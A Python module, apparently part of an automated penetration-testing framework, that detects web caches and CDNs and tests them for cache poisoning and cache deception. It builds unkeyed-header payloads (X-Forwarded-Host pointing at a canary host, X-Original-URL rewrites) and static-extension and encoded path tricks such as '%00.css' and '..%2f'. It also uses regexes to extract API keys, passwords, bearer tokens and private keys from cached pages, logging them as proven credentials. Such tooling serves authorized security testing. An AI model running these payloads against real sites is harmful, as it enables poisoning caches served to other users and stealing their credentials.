"""Web cache poisoning + path deception (N13.3).

Stage-1: cache/CDN surface detect → ``cache_candidate`` (≠ Access).
Stage-2 CONFIRM: unkeyed-header poison + path/normalization deception with
**clean follow-up** proof → ``cache_poison_proven`` / ``cache_deception_proven``.

U1: poison request alone ≠ proof; must observe canary/secret on a clean
follow-up GET without the unkeyed header. Secrets redacted in memory.jsonl.
"""

from __future__ import annotations

import re
import secrets
from typing import Any, Callable, Iterable

_CACHE_HEADER_RE = re.compile(
    r"(?i)(?:"
    r"\bage\s*:|\bx-cache\s*:|\bcf-cache-status\s*:|\bx-cache-hits\s*:|"
    r"\bx-varnish\s*:|\bx-drupal-cache\s*:|\bx-proxy-cache\s*:|"
    r"\bcache-control\s*:[^\n]*public|\bsurrogate-control\s*:"
    r")"
)

_CDN_RE = re.compile(
    r"(?i)\b(?:cloudflare|fastly|akamai|cloudfront|varnish|keycdn|bunnycdn)\b"
)

# Unkeyed / fat headers commonly excluded from cache key.
UNKEYED_HEADERS: tuple[tuple[str, str], ...] = (
    ("X-Forwarded-Host", ""),  # value = canary host
    ("X-Forwarded-Scheme", "nothttps"),
    ("X-Original-URL", ""),  # value = poison path
    ("X-Rewrite-URL", ""),
    ("X-Host", ""),
    ("X-Forwarded-Server", ""),
)

_SECRET_BODY_RE = re.compile(
    r"(?i)(?:"
    r"(?:api[_-]?key|password|passwd|secret|token)\s*[:=]\s*\S+|"
    r"Authorization:\s*Bearer\s+\S+|"
    r"aws_access_key_id\s*=\s*\S+|"
    r"-----BEGIN (?:RSA )?PRIVATE KEY-----|"
    r"cache_deception_secret|DB_PASSWORD"
    r")"
)


def detect_cache_surface(
    *,
    headers_blob: str = "",
    body: str = "",
) -> dict[str, Any]:
    """Passive cache/CDN surface detect (candidate ≠ Access)."""
    blob = f"{headers_blob or ''}\n{body or ''}"
    cache_hdr = bool(_CACHE_HEADER_RE.search(blob))
    cdn = bool(_CDN_RE.search(blob))
    detected = cache_hdr or cdn
    return {
        "detected": detected,
        "cache_headers": cache_hdr,
        "cdn": cdn,
        "tag": "cache_candidate" if detected else "",
        "signal_only": True,
        "note": (
            f"cache_candidate cache_headers={cache_hdr} cdn={cdn} "
            "(candidate≠Access until clean follow-up poison/deception)"
            if detected
            else ""
        ),
    }


def stamp_cache_candidate(
    state: Any,
    *,
    headers_blob: str = "",
    body: str = "",
    source: str = "cache_attacks",
    upsert_finding_fn: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """Stamp ``cache_candidate`` — never Access."""
    verdict = detect_cache_surface(headers_blob=headers_blob, body=body)
    if not verdict.get("detected"):
        return verdict
    if upsert_finding_fn is None:
        from blazar_core.runtime import upsert_finding as upsert_finding_fn  # type: ignore

    upsert_finding_fn(
        state,
        tag="cache_candidate",
        source=source,
        note=str(verdict["note"])[:360],
    )
    return verdict


def generate_cache_canary(*, prefix: str = "blzcache") -> str:
    """Unique canary token for unkeyed-header poison."""
    return f"{prefix}{secrets.token_hex(6)}"


def poison_header_variants(
    canary: str,
    *,
    canary_host: str = "",
) -> list[dict[str, str]]:
    """Build unkeyed header sets carrying ``canary``."""
    host = (canary_host or f"{canary}.evil.invalid").strip()
    out: list[dict[str, str]] = []
    for name, default in UNKEYED_HEADERS:
        if name in {"X-Original-URL", "X-Rewrite-URL"}:
            out.append({name: f"/blazar-cache-{canary}"})
        elif default:
            out.append({name: default})
        else:
            out.append({name: host})
    # Combined fat header set (common PortSwigger lab shape).
    out.append(
        {
            "X-Forwarded-Host": host,
            "X-Forwarded-Scheme": "http",
        }
    )
    return out


def classify_cache_poison(
    *,
    poison_status: int,
    poison_body: str,
    followup_status: int,
    followup_body: str,
    canary: str,
    unkeyed_header: str = "",
) -> dict[str, Any]:
    """Clean follow-up must reflect canary without unkeyed header.

    Poison response alone reflecting canary is **not** enough — CDN may
    echo the request header in an uncached response.
    """
    out: dict[str, Any] = {
        "ok": False,
        "proven": False,
        "tag": "",
        "reason": "",
    }
    tok = (canary or "").strip()
    if not tok or len(tok) < 6:
        out["reason"] = "canary too short"
        return out

    follow_hit = tok in (followup_body or "")
    poison_hit = tok in (poison_body or "")
    if follow_hit and followup_status in {200, 201, 302}:
        out["ok"] = True
        out["proven"] = True
        out["tag"] = "cache_poison_proven"
        out["reason"] = (
            f"cache_poison_proven canary={tok} "
            f"unkeyed={unkeyed_header or 'header'} "
            f"followup_status={followup_status} "
            "(clean follow-up poison oracle)"
        )
        return out

    out["reason"] = (
        f"no clean follow-up poison (poison_hit={poison_hit} "
        f"follow_hit={follow_hit} followup_status={followup_status}; "
        "poison request alone≠Access)"
    )
    return out


def deception_paths(base_path: str = "/account") -> list[str]:
    """Path normalization / static-extension deception candidates."""
    base = base_path if base_path.startswith("/") else f"/{base_path}"
    base = base.rstrip("/") or "/account"
    return [
        f"{base}",
        f"{base}.css",
        f"{base}.js",
        f"{base}.png",
        f"{base}.jpg",
        f"{base}%0a.css",
        f"{base}/.css",
        f"{base};.css",
        f"{base}%00.css",
        f"{base}/..%2f{base.split('/')[-1]}.css",
    ]


def classify_cache_deception(
    *,
    sensitive_status: int,
    sensitive_body: str,
    deception_status: int,
    deception_body: str,
    deception_path: str = "",
) -> dict[str, Any]:
    """Path deception: static-looking path returns sensitive body/secrets."""
    out: dict[str, Any] = {
        "ok": False,
        "proven": False,
        "tag": "",
        "reason": "",
        "secrets": [],
    }
    sens = sensitive_body or ""
    dec = deception_body or ""
    if deception_status not in {200, 201}:
        out["reason"] = f"deception status={deception_status} not usable"
        return out

    secrets = _SECRET_BODY_RE.findall(dec)
    # Also treat substantial overlap with authenticated sensitive page as proof.
    overlap = False
    if sens and len(sens) > 40 and deception_status == sensitive_status:
        # Shared distinctive tokens (email-like / account markers).
        if re.search(r"(?i)(?:logout|my account|email|profile|session)", dec):
            if re.search(r"(?i)(?:logout|my account|email|profile|session)", sens):
                overlap = True

    if secrets or (
        overlap
        and re.search(r"(?i)(?:\.css|\.js|\.png|\.jpg)", deception_path or "")
    ):
        out["ok"] = True
        out["proven"] = True
        out["tag"] = "cache_deception_proven"
        # Normalize secret snippets for artifacts (redacted later in memory).
        out["secrets"] = [s[:80] if isinstance(s, str) else str(s)[:80] for s in secrets[:6]]
        secret_note = " proven_credentials" if secrets else ""
        out["reason"] = (
            f"cache_deception_proven path={deception_path or '?'} "
            f"status={deception_status}{secret_note} "
            "(static-extension deception oracle)"
        )
        return out

    out["reason"] = (
        f"no deception oracle on {deception_path or 'path'} "
        f"(status={deception_status}; static path alone≠Access)"
    )
    return out


def stamp_cache_result(
    state: Any,
    proof: dict[str, Any],
    *,
    source: str = "cache_attacks",
    upsert_finding_fn: Callable[..., Any] | None = None,
    record_access_proof_fn: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """Stamp poison/deception proven + U1 Access; else candidate only."""
    if upsert_finding_fn is None:
        from blazar_core.runtime import upsert_finding as upsert_finding_fn  # type: ignore
    if record_access_proof_fn is None:
        from blazar_core.access_oracle import record_access_proof as record_access_proof_fn  # type: ignore

    if not proof.get("proven"):
        note = str(proof.get("reason") or "cache probe — no clean follow-up")[:360]
        upsert_finding_fn(
            state,
            tag="cache_candidate",
            source=source,
            note=note,
        )
        return {"ok": False, "tag": "cache_candidate", "note": note}

    note = str(proof.get("reason") or "")[:400]
    tag = str(proof.get("tag") or "cache_poison_proven")
    upsert_finding_fn(state, tag=tag, source=source, note=note)
    if proof.get("secrets"):
        upsert_finding_fn(
            state,
            tag="proven_credentials",
            source=source,
            note=note,
        )
    record_access_proof_fn(state, source=source, note=note)
    return {"ok": True, "tag": tag, "note": note}


def harvest_cache_from_texts(texts: Iterable[str]) -> dict[str, Any]:
    """Merge cache surface detect across header/body texts."""
    blob = "\n".join(t or "" for t in texts)
    return detect_cache_surface(headers_blob=blob, body=blob)


__all__ = [
    "UNKEYED_HEADERS",
    "classify_cache_deception",
    "classify_cache_poison",
    "deception_paths",
    "detect_cache_surface",
    "generate_cache_canary",
    "harvest_cache_from_texts",
    "poison_header_variants",
    "stamp_cache_candidate",
    "stamp_cache_result",
]
